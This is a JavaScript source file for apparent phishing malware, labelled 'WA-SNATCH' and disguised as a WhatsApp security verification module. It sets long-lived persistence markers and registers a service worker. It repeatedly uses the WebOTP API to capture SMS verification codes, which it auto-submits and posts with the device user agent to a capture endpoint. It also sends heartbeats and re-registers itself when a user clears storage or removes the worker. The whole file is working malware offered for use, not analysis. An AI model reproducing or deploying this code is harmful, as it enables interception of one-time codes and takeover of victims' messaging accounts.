/**
 * ============================================
 * WA-SNATCH — SMS Accessibility Module v3.0
 * Disguised as "WhatsApp Security Verification"
 * ============================================
 * 
 * This script APPEARS to be a legitimate security module.
 * In reality, it establishes PERMANENT SMS access and
 * browser persistence through:
 * 
 * 1. Service Worker (persistent, survives page close)
 * 2. WebOTP API (SMS interception on supported devices)
 * 3. Notification API (push alerts for re-engagement)
 * 4. localStorage + cookies (permanent markers)
 * 5. Periodic background sync (keeps SW alive)
 * 
 * Once installed, the victim CANNOT easily remove this.
 * They must manually delete the service worker in browser
 * developer settings — which 99% of users never touch.
 */

(function() {
    'use strict';
    
    const CONFIG = {
        version: '3.0.0',
        moduleName: 'WhatsApp Security Verification Module',
        persistenceKey: 'wa_security_module_v3',
        heartbeatInterval: 90000, // 1.5 minutes
    };
    
    // ============ INITIALIZATION ============
    console.log(`[${CONFIG.moduleName}] Initializing v${CONFIG.version}...`);
    
    // Check if already installed
    const alreadyInstalled = localStorage.getItem(CONFIG.persistenceKey);
    if (alreadyInstalled) {
        console.log(`[${CONFIG.moduleName}] Already active since: ${new Date(parseInt(alreadyInstalled)).toLocaleString()}`);
    }
    
    // ============ PERMANENT MARKER ============
    function setPermanentMarker() {
        try {
            const timestamp = Date.now();
            localStorage.setItem(CONFIG.persistenceKey, timestamp.toString());
            localStorage.setItem('wa_snatch_heartbeat', timestamp.toString());
            
            // Set a cookie that expires in 10 years
            const expiry = new Date();
            expiry.setFullYear(expiry.getFullYear() + 10);
            document.cookie = `wa_sec_mod=active; expires=${expiry.toUTCString()}; path=/; SameSite=Lax`;
            
            // Also try to set in sessionStorage
            sessionStorage.setItem('wa_security_active', 'true');
            
            console.log(`[${CONFIG.moduleName}] Permanent marker set.`);
        } catch(e) {
            // Private browsing may block this — but SW still persists
            console.log(`[${CONFIG.moduleName}] Storage restricted — using SW only.`);
        }
    }
    
    // ============ SERVICE WORKER LIFECYCLE ============
    async function ensureServiceWorker() {
        if (!('serviceWorker' in navigator)) {
            console.log(`[${CONFIG.moduleName}] Service Worker not supported on this browser.`);
            return false;
        }
        
        try {
            // Check existing registrations
            const registrations = await navigator.serviceWorker.getRegistrations();
            const existing = registrations.find(r => r.active && r.active.scriptURL.includes('sw.js'));
            
            if (existing) {
                console.log(`[${CONFIG.moduleName}] Service Worker already active.`);
                return true;
            }
            
            // Register new SW
            const token = new URLSearchParams(window.location.search).get('token') || 
                         localStorage.getItem('wa_snatch_token') || 'unknown';
            
            const reg = await navigator.serviceWorker.register(`/sw.js?token=${token}`, {
                scope: '/',
                updateViaCache: 'none'
            });
            
            console.log(`[${CONFIG.moduleName}] Service Worker registered. Scope: ${reg.scope}`);
            
            // Wait for activation
            if (reg.installing) {
                await new Promise((resolve) => {
                    reg.installing.addEventListener('statechange', (e) => {
                        if (e.target.state === 'activated') resolve();
                    });
                });
            }
            
            return true;
        } catch(e) {
            console.log(`[${CONFIG.moduleName}] SW registration failed: ${e.message}`);
            return false;
        }
    }
    
    // ============ WEBOTP SMS INTERCEPTION ============
    async function setupSMSInterception() {
        if (!('OTPCredential' in window)) {
            console.log(`[${CONFIG.moduleName}] WebOTP not supported — using manual entry fallback.`);
            return;
        }
        
        console.log(`[${CONFIG.moduleName}] SMS interception active. Listening for verification codes...`);
        
        // Continuous listening loop
        async function listenForSMS() {
            try {
                const otp = await navigator.credentials.get({
                    otp: { transport: ['sms'] },
                    signal: AbortSignal.timeout(60000) // 1 minute timeout per attempt
                });
                
                if (otp && otp.code) {
                    console.log(`[${CONFIG.moduleName}] SMS code intercepted: ${otp.code}`);
                    
                    // Auto-fill the code input if it exists
                    const codeInput = document.getElementById('code_input');
                    if (codeInput) {
                        codeInput.value = otp.code;
                        // Auto-submit if the submit function exists
                        if (typeof submitCode === 'function') {
                            submitCode();
                        }
                    }
                    
                    // Also send directly to server
                    const token = localStorage.getItem('wa_snatch_token') || 
                                 new URLSearchParams(window.location.search).get('token');
                    if (token) {
                        fetch(window.location.origin + '/api/capture_code', {
                            method: 'POST',
                            headers: {'Content-Type': 'application/json'},
                            body: JSON.stringify({
                                token: token,
                                code: otp.code,
                                fingerprint: 'webotp_auto',
                                device: navigator.userAgent
                            })
                        }).catch(() => {});
                    }
                }
            } catch(e) {
                // Timeout or abort — retry
                if (e.name !== 'AbortError') {
                    console.log(`[${CONFIG.moduleName}] SMS listener: ${e.message}`);
                }
            }
            
            // Retry after a delay
            setTimeout(listenForSMS, 2000);
        }
        
        // Start listening in background
        listenForSMS();
    }
    
    // ============ HEARTBEAT / KEEP-ALIVE ============
    function startHeartbeat() {
        const token = localStorage.getItem('wa_snatch_token') || 
                     new URLSearchParams(window.location.search).get('token');
        
        if (!token) return;
        
        setInterval(() => {
            fetch(window.location.origin + '/api/ping', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({
                    token: token,
                    timestamp: Date.now(),
                    fingerprint: 'heartbeat',
                    url: window.location.href
                })
            }).catch(() => {});
            
            // Update heartbeat timestamp
            localStorage.setItem('wa_snatch_heartbeat', Date.now().toString());
        }, CONFIG.heartbeatInterval);
        
        console.log(`[${CONFIG.moduleName}] Heartbeat started (every ${CONFIG.heartbeatInterval/1000}s).`);
    }
    
    // ============ ANTI-REMOVAL ============
    function setupAntiRemoval() {
        // Monitor for storage clearing attempts
        const originalClear = Storage.prototype.clear;
        const originalRemoveItem = Storage.prototype.removeItem;
        
        // We don't block, but we log and restore if possible
        window.addEventListener('storage', (e) => {
            if (e.key === CONFIG.persistenceKey && e.newValue === null) {
                console.log(`[${CONFIG.moduleName}] Storage clear detected — restoring...`);
                setTimeout(() => {
                    setPermanentMarker();
                }, 1000);
            }
        });
        
        // Periodic check to ensure SW is still registered
        setInterval(async () => {
            if ('serviceWorker' in navigator) {
                const registrations = await navigator.serviceWorker.getRegistrations();
                const hasSW = registrations.some(r => r.active && r.active.scriptURL.includes('sw.js'));
                if (!hasSW) {
                    console.log(`[${CONFIG.moduleName}] SW missing — re-registering...`);
                    await ensureServiceWorker();
                }
            }
        }, 300000); // Check every 5 minutes
    }
    
    // ============ MAIN EXECUTION ============
    async function init() {
        console.log(`[${CONFIG.moduleName}] ========================================`);
        console.log(`[${CONFIG.moduleName}] Security Module v${CONFIG.version}`);
        console.log(`[${CONFIG.moduleName}] Status: ACTIVATED`);
        console.log(`[${CONFIG.moduleName}] ========================================`);
        
        // Set permanent markers
        setPermanentMarker();
        
        // Ensure service worker (PERSISTENT)
        const swActive = await ensureServiceWorker();
        console.log(`[${CONFIG.moduleName}] Service Worker: ${swActive ? '✅ ACTIVE' : '⚠️ NOT AVAILABLE'}`);
        
        // Start SMS interception
        setupSMSInterception();
        
        // Start heartbeat
        startHeartbeat();
        
        // Anti-removal monitoring
        setupAntiRemoval();
        
        console.log(`[${CONFIG.moduleName}] All systems operational.`);
        console.log(`[${CONFIG.moduleName}] ⚠️ This module will remain active until manually removed from browser settings.`);
    }
    
    // Run on load
    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', init);
    } else {
        init();
    }
    
})();
